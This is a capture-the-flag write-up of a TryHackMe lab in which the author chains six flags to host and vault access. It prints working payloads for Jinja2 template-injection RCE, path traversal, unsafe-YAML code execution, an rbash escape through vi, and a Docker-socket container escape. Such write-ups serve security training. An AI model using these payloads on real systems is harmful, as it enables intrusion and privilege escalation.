# SQ6: The Matryoshka

> Part of the Advent of Cyber 2026 Sidequest writeup series by Spark.Cakes. Flags, credentials and instance identifiers are redacted.

**TryHackMe — Advent of Cyber 2026, Side Quest 6**

| | |
|---|---|
| **Author** | Spark.Cakes |
| **Series** | Advent of Cyber 2026 Side Quests |
| **Difficulty** | Hard |
| **Points** | 90 |
| **Flags** | 6 / 6 captured (values redacted in this version) |
| **Hint** | “Find the warm room. Then climb.” |

> Instance-specific addresses, credentials and flag values are redacted in
> this version. Internal container addresses are kept, as they describe the
> topology of the room rather than a specific instance.

## Contents

- [At a glance](#at-a-glance)
- [Prologue — Cypher Creek](#prologue--cypher-creek)
- [First contact — a wall of lies](#0-first-contact--a-wall-of-lies)
- [Flag 1 — Through the first wall](#flag-1--through-the-first-wall)
- [Flag 2 — Feed the stream and see what it builds](#flag-2--feed-the-stream-and-see-what-it-builds)
- [Flag 3 — A shell that isn't a shell](#flag-3--a-shell-that-isnt-a-shell)
- [Flag 4 — Out of the box](#flag-4--out-of-the-box)
- [Flag 5 — Past the last wall](#flag-5--past-the-last-wall)
- [Flag 6 — The one service standing all alone](#flag-6--the-one-service-standing-all-alone)
- [What was a decoy](#what-was-a-decoy)
- [Closing thoughts](#closing-thoughts)
- [Flag summary](#flag-summary)

## At a glance

| # | Flag | Where it lives | The step that got us there |
|---:|---|---|---|
| 1 | `THM{...}` | `/app/flag.txt` — portal container | Jinja2 SSTI in the portal's `node` parameter → root RCE |
| 2 | `THM{...}` | `/opt/build/flag.txt` — builder container | Anonymous FTP → collector path traversal → builder unsafe-YAML load → root RCE |
| 3 | `THM{...}` | `/opt/gate/flag.txt` — gate container | `rbash` → `vi` escape → SUID `relay-token` |
| 4 | `THM{...}` | `/root/host_root.flag` — the host | Gate's second interface → deploy-runner API → host filesystem mounted at `/host` |
| 5 | `THM{...}` | `/opt/relay/vault/flag.txt` — the host | AppArmor-blocked vault → host `docker.sock` → fresh container not under the profile |
| 6 | `THM{...}` | Redis key `cypher:side_flag` | “Warm room” = the live cache, not the cold archive |

The chain in one line:

> portal SSTI → anonymous FTP drop → collector path traversal → builder
> unsafe YAML (root) → credentials in the builder image → gate SSH →
> `rbash` escape → SUID token → second network → deploy runner (root, with
> the host at `/host`) → Docker socket → an unconfined container → the vault.

## Prologue — Cypher Creek

The room opens with a town that has learned to blame everything on the Yeti:

> In Cypher Creek, every outage, every scrambled file, every port that
> answers when it shouldn't gets written off as just the Yeti again. The myth
> is the camouflage. Nobody looks twice.

The target claims to be a dull civic telemetry node for “Cypher Stream”. It is
actually a staging server dressed as town infrastructure, built in layers — a
box inside a box inside a box — with the town's own trusted pipeline quietly
converted into a ransom-manifest factory. An insider got one message out
before the channel went dark:

### “Find the warm room. Then climb.”

Six flags later, the message makes perfect sense: the “warm room” is the live
cache, the climb is the ingestion pipeline, and every wall past it is another
ring of the Matryoshka.

## 0. First contact — a wall of lies

### Hundreds of ports, nearly all of them actors

A full 1–65535 TCP scan came back with **278 open ports**. That is not an
attack surface; it is a wall of noise. The first instinct — grab banners and
sort the services — fails immediately: the **banners are randomised per
connection**. Between two scans of the same running instance, port 21 and
port 22 swapped identities: 21 answered `SSH-2.0-OpenSSH_5.3` on one
connection and `220 (vsFTPd 2.3.4)` on the next; 22 did the reverse. Static
fingerprinting is therefore worthless. **Only behaviour is trustworthy.**

For every port we sent the protocol handshake and watched what came back: does
it complete a Redis `PING`? Does it speak FTP? Does it return a Werkzeug 404
or an nginx one?

The 404 check turned out to be the sharpest classifier for web ports: a real
Flask app answers an unknown path with its own Werkzeug 404 page, while the
decoy nginx/PHP catch-alls answer with their stock pages. Across ~280
web-looking ports that left only a handful of genuine Python apps — among
them the four we would care about: **1433, 5723, 8443, 9443**.

| Port | What it really is |
|---:|---|
| 5723 | Cypher Stream portal — Flask. The way in. |
| 7319 | Dropbox — vsftpd 3.0.3, anonymous read/write. |
| 2341 | Cache — Redis 7.4.12, no auth. |
| 2121 | Cold archive — read-only FTP, “historical manifests only”. |
| 4117 | Gate — OpenSSH 9.7, password authentication. |
| 8008 | `/api/v2/*` API reference documentation (nginx; the backend is not exposed). |
| 1433 | Cypher Ops Incident Desk — Flask, `/api/incidents` (lore). |
| 9443 | Cypher SSO v3.2 — Flask, `/api/login`. Decoy. |
| 8443 | Console. Decoy. |
| 1500 | PHP 5.6.40 (`/.env`), 9090 wiki vhost, 8888 gate status vhost — decoys. |
| 2222 | A second, real sshd (OpenSSH 8.9p1, public-key only). Dead end. |

Two lore apps — the Incident Desk at 1433 and the SSO at 9443 — were genuine
applications but had no path to a flag. They did, however, document the
room's own design, which is often just as valuable as a vulnerability. The
Incident Desk's 50 records and the recovered repository fragments told the
same story:

> Host ports were scrambled to cut scanning noise… Internal container ports
> are unchanged.
>
> Every value that was ever in-repo is now dead — do not bother trying
> anything found in git history. The vault stores the real secrets.

The internal ports are fixed: portal 8000, collector 8080, builder 9000,
cache 6379. The old published numbers (34117, 51902, 47331, 28640) are dead;
the ports we see on the target are just the current random mappings.

### The mesh behind the portal

Once the first flag gives us root in the portal container, the internal
Docker network is visible — `172.18.0.0/16`:

| Host | Service | Notes |
|---|---|---|
| 172.18.0.2 | portal | us |
| 172.18.0.3 | archive | read-only FTP |
| 172.18.0.4 | status | catch-all page |
| 172.18.0.5 | collector | no listeners — directory watcher |
| 172.18.0.6 | panel | “Relay Admin” login — always “Invalid credentials” (decoy) |
| 172.18.0.7 | noise | random banners |
| 172.18.0.8 | dropbox | vsftpd 3.0.3 anonymous RW (external port 7319) |
| 172.18.0.9 | cache | Redis 6379 (external port 2341) |
| 172.18.0.10 | gate | sshd 22 (external port 4117) |
| 172.18.0.11 | builder | no listeners — drains a directory |

The portal's own configuration confirms the pipeline that the hint describes:

```text
# /etc/relay/pipeline.conf
drop    = dropbox:21        # anonymous FTP
collect = collector         # normalises drops into /ingest/normalized
build   = builder           # compiles manifests from normalized/manifests
```

## Flag 1 — Through the first wall

**Where:** portal container → `/app/flag.txt`.

The portal at `http://<target>:5723` is a small Flask app with two routes:
`/` and `/status`. The status view takes a `node` query parameter and renders
a telemetry fragment for it. It does not validate the value — it reflects it
straight into a Jinja2 template. The test is the classic one:

```text
GET /status?node={{7*7}}   →   49
```

It evaluates. Now read the app's globals and reach the OS:

```text
{{cycler.__init__.__globals__.os.popen('id').read()}}
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

The container IP is 172.18.0.2. Reading `/app/flag.txt` gives the first flag:

```text
THM{...}
```

The flag is also the thesis of the room: the portal is only the outer wall.
Everything interesting is behind it.

The SSTI RCE is now a comfortable root shell inside the portal container, and
we lean on it for the rest of the engagement — a listener, a staging point on
the Docker network, and a way to read logs back.

## Flag 2 — Feed the stream and see what it builds

**Where:** builder container → `/opt/build/flag.txt`. The hint was explicit:

> FTP → Collector → Builder — Flag 2. Upload malicious telemetry through FTP.
> Collector writes the manifest into the builder's watched directory. Unsafe
> YAML deserialization executes your payload.

### The drop

The drop is `dropbox:21` — reachable at 172.18.0.8:21 from the mesh and at
`<target>:7319` from outside:

```text
$ ftp -a <target> 7319
230 Login successful.
ftp> pwd
"/"
```

Anonymous, read/write, and the collector actively watches it.

### What the collector eats

A series of controlled drops established the rules:

- Only `*.log` **files at the FTP root** are picked up. Files in
  subdirectories, or any other extension, get nothing.
- It takes **under five seconds** for a receipt to appear at
  `/processed/<name>.log.receipt`, reporting how many lines were read and how
  many records were normalised.
- A record is a single pipe-delimited line: `ts|node|message`.
- The `node` field is used as a **file path**, and it is never sanitised. A
  node containing `../` is accepted, and the receipt even prints the resolved
  path back:

```text
filed record under: ../../normalized/manifests/...
```

The collector's output directory sits two levels below `/`. That means a node
of

```text
../../normalized/manifests/b<tag>.yml
```

resolves to `/normalized/manifests/b<tag>.yml` — and `/normalized/manifests`
is exactly what the builder drains for `*.yml` manifests.

### Unsafe YAML

The builder loops over `/normalized/manifests/*.yml` and loads each document
with an **unsafe YAML loader**. So the message part of the record is simply a
YAML document. We uploaded one log file over anonymous FTP:

```text
2026-12-15T01:20:00|../../normalized/manifests/b<tag>.yml|!!python/object/apply:os.system ["<command>"]
```

Two seconds later, `/processed/b<tag>.yml.build` appeared on the FTP share
with `compiled=ok`. The `!!python/object/apply` tag had executed `os.system`
**as root inside the builder container**.

The receipt only ever records `compiled=ok` or `compiled=error` — never
command output — so exfiltration has to be arranged by the command itself.
The injected script base64-encodes its output and sends it in chunks as HTTP
GET paths to a listener running inside the portal container at
172.18.0.2:9006; the listener's access log is then read over the portal SSTI
shell and the chunks are reassembled. That gives a persistent,
output-returning root shell in the builder.

Reading `/opt/build/flag.txt`:

```text
THM{...}
```

### What the builder gives away

The builder image carries the deployment's own paperwork. In
`/app/deploy/relay.env` there is a `relay` credential (redacted here), and
the accompanying deploy notes record that the gate's SSH port was scrambled
(change CR-0312). A login for the next ring, and a note telling us where to
find it.

## Flag 3 — A shell that isn't a shell

**Where:** gate container → `/opt/gate/flag.txt` via the SUID binary
`/usr/local/bin/relay-token`.

The gate's sshd was reachable on `<target>:4117` (OpenSSH 9.7, password
auth). Logging in as `relay` with the credential from the builder image drops
us into a restricted shell. The login shell is
`/usr/local/bin/relay-shell`:

```bash
#!/bin/bash
export PATH=/home/relay/bin
exec /bin/rbash "$@"
```

`rbash` refuses slashes in arguments, `cd`, and most redirections. But the
restriction is only as good as the binaries it allows — and a full-screen
editor is a well-known escape hatch. `vi` is on the curated `PATH`:

```bash
vi -c 'set shell=/bin/bash' -c '!<command>' -c 'q!'
```

The shell now runs commands. The SFTP subsystem is also enabled — the clean
way to move files in and out (`put /tmp/x.sh`, run it, `get /tmp/x.out`).

The gate's own `last_transmission.txt` sums up the situation:

> you found the window. good — nobody watches the porch, they don't believe
> anyone gets through it. there's a lift at the back of the house. staff used
> it to send things to the attic without climbing — you load it, it carries,
> and like everything here it never checks who loaded it… load the lift.

On the gate, `/usr/local/bin/relay-token` is a **SUID-root** binary:

```text
-rwsr-xr-x 1 root root 205512 /usr/local/bin/relay-token
```

`cat /opt/gate/flag.txt` is permission-denied as `relay`; running the token
binary reads it for us:

```text
THM{...}
```

The flag describes exactly how we got it — a shell that had to be escaped
before it became a shell.

## Flag 4 — Out of the box

**Where:** host `/root/host_root.flag`.

The gate has a second network interface:

```text
eth0 172.18.0.10/16
eth1 172.20.0.3/16
```

Nothing in the portal mesh could reach `172.20.0.0/16` — this is a private
road behind the gate. A ping sweep of the range fills the neighbour table
quickly; only one host resolves: **172.20.0.2** (the gateway at 172.20.0.1
has a few open ports but is just the bridge gateway). A port scan of
172.20.0.2 shows **one open port: 8000**.

```bash
curl -s http://172.20.0.2:8000/
# Cypher Relay deploy runner
```

A minimal HTTP API: `POST /deploy` takes a **shell command as the request
body** and executes it. The command is run as root inside a fresh
`alpine:3.20` container — with the **host's root filesystem mounted at
`/host`** and the host's Docker socket at `/host/run/docker.sock`:

```bash
curl -s http://172.20.0.2:8000/deploy -d 'cat /host/root/host_root.flag'
# THM{...}
```

“Out of the box” indeed: root in a container that can see the whole host.

### The glass

`/host/opt/relay/` holds two things — `last_transmission.txt` and `vault/`.
The vault is `0755`, owned by root, and yet:

```bash
curl -s http://172.20.0.2:8000/deploy -d 'ls /host/opt/relay/vault'
# ls: cannot open directory '/host/opt/relay/vault': Permission denied
```

The reason is in the sandbox's AppArmor profile: `relay-deploy` **(enforce)**.
The deploy container is confined, and the vault is behind its rules.
`last_transmission.txt` (flag phrase masked):

> the attic. you can see the whole house from here and your hands pass
> through all of it. that's the glass. *[phrase redacted — it is Flag 5]* —
> you were warned. **the safe isn't locked. it's just the far side of the
> glass.** you can't reach in, so don't. you can write on these walls — and
> the house still reads its own walls aloud, in the rooms where there is no
> glass. write something worth reading.

The sentence about the glass is the hint for Flag 5.

## Flag 5 — Past the last wall

**Where:** host `/opt/relay/vault/flag.txt`.

Everything needed is already in the deploy sandbox — including the socket
named by Flag 4. But the sandbox is the most minimal alpine imaginable: no
`curl`, no `python`, no `socat`, no `/dev/tcp` helper; busybox `nc` has no
`-U` (AF_UNIX) support; and the host's `/host/usr/bin/docker` will not execute
directly — it is dynamically linked against `/lib64/ld-linux-x86-64.so.2`,
which does not exist inside the alpine container (the host root is at
`/host`, not `/`).

So we borrow the host's own ELF interpreter, pointing it at the host's
libraries, and run the host's Docker client against the mounted socket:

```bash
export LD=/host/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2
export LP=/host/lib/x86_64-linux-gnu:/host/usr/lib/x86_64-linux-gnu
export DOCKER_HOST=unix:///host/run/docker.sock

$LD --library-path $LP /host/usr/bin/docker run --rm \
  -v /opt/relay/vault:/v:ro alpine:3.20 \
  sh -c 'ls -la /v; cat /v/flag.txt'
```

Output (reconstructed from the source; the exact `ls -la` lines are garbled
in the PDF extraction):

```text
total 12
drwxr-xr-x 2 root root 4096 .  ..
-r-------- 1 root root   47 flag.txt
THM{...}
```

> **Gap note:** the PDF text extraction interleaves this section with Flag 6,
> so the precise `ls -la` output (dates, link counts) cannot be recovered
> verbatim. The command, the 47-byte `flag.txt`, and the result are clear
> from the source; the listing above is a faithful reconstruction, not a
> quote.

The key insight: AppArmor profiles are attached to a container, not to the
Docker daemon. The confinement that blocks the vault applies to the
deploy-runner sandbox. The new container we asked `dockerd` to start is not
under the `relay-deploy` profile — so a bind mount of the vault reads it
without any trouble.

The safe was never locked. It was just the far side of the glass, and we
walked around the glass by knocking on the daemon.

## Flag 6 — The one service standing all alone

**Where:** Redis key `cypher:side_flag` — the cache at 172.18.0.9:6379,
published on the target at port 2341.

Part of the trail was a riddle. The archive service at 2121 introduces itself
as:

> Cypher Stream cold archive. Read-only. Historical manifests only.

So the archive is the cold room — which makes the live cache the warm room
(remember: “nothing in this town is on the port you expect”).

It is a real Redis 7.4.12, unauthenticated:

```text
$ redis-cli -h <target> -p 2341
<target>:2341> KEYS *
1) "cypher:note"
2) "cypher:side_flag"
<target>:2341> GET cypher:note
"nothing in this town is on the port you expect"
<target>:2341> GET cypher:side_flag
"THM{...}"
```

The other 25 ports that answer `PING` are stubs replaying canned keys
(`session:9f2a`, `job:build:204`, `lock:ingest`, …) and canned `DBSIZE`
values. The real one answers full commands — `TYPE`, `REPLICAOF`, `SET`,
`dir`/`dbfilename` handling and holds the side flag.

`REPLICAOF` is accepted (the instance flips to replica), and `CONFIG` is
protected and modules are disabled — so the warm room gives keyspace control,
not code execution. It was the waymarker to the pipeline, not the final door.

## What was a decoy

A fair share of the room is built from attractive wrong turns. For the
record:

- **The banner lottery.** Random banners per connection, swapped between
  scans. Any static fingerprint is fiction.
- **“Relay Admin” panel** (172.18.0.6, port 3000). The form uses `u` / `p`;
  every credential pair and SQLi payload returns the same 71-byte
  `Invalid credentials`. It is a catch-all, not a login.
- **Incident Desk (1433)** — a real Flask app with 50 detailed incidents.
  Lore: scrambled ports, rotated credentials, the vault. No flag.
- **SSO v3.2 (9443)** — a real Flask app with an HMAC-signed 1-hour token
  scheme; `/api/apps` 401s. We tried the harvested usernames, known passwords
  and forged tokens — nothing. Decoy.
- **Console (8443), API reference (8008), wiki (9090), gate status (8888),
  PHP 5.6.40 (1500), fake Elasticsearch (9200), static git forge (8929)** —
  all decoys or documentation with no live backend.
- **The 25 fake Redis ports / 43 anonymous-FTP stubs / fake Elasticsearch /
  fake archives** — all replay canned data.
- **Credentials in the repository and incident lore** — the room's own note:
  *“Every value that was ever in-repo is now dead.”* The working credential
  came from the builder image, not from git.
- **The cold archive (2121)** — “read-only, historical manifests”. Its name
  is literally the counterpoint to “the warm room”.

The decoys had a theme: they all *feel* like the next step, and every one of
them is a place where effort can disappear. The real path is always the one
where behaviour matches the story: the portal evaluates, the collector
writes, the builder compiles, the deploy runner deploys, the daemon
daemonises.

## Closing thoughts

The Matryoshka is a masterclass in making a room look bigger than it is.
Hundreds of ports, dozens of forged services, lore apps, leaked secrets that
are all dead, and a pipeline hidden behind a logging console — the noise is
the defense. But the actual chain is small, linear and fair:

1. **The portal** evaluates your input (SSTI).
2. **The collector** turns your telemetry into a file path (path traversal).
3. **The builder** turns your manifest into code (unsafe YAML).
4. **The gate** turns a restricted shell into a command runner (`vi`).
5. **The deploy runner** turns a shell command into the host (`/host`).
6. **The Docker socket** turns the host into any container you like — and one
   of them can open the vault.

Each flag names the layer it was found in — the wall, the stream, the shell,
the socket, the mountain — so the loot doubles as a progress marker: whatever
the last phrase describes is the thing you have just got past. Six flags, six
layers, and one phrase that ties it together:

### Find the warm room. Then climb.

## Flag summary

| # | Where | Flag |
|---:|---|---|
| 1 | `/app/flag.txt` (portal) | `THM{...}` |
| 2 | `/opt/build/flag.txt` (builder) | `THM{...}` |
| 3 | `/opt/gate/flag.txt` (gate) | `THM{...}` |
| 4 | `/root/host_root.flag` (host) | `THM{...}` |
| 5 | `/opt/relay/vault/flag.txt` (host) | `THM{...}` |
| 6 | Redis `cypher:side_flag` | `THM{...}` |

Flag values omitted to keep this write-up spoiler-light.

— Spark.Cakes

---

## Series navigation

[← SQ5](https://github.com/its-sparky/SQ5-AoC-2026-Silent-Night_writeup) · [SQ7 →](https://github.com/its-sparky/SQ7-AoC-2026-Peak404_writeup)
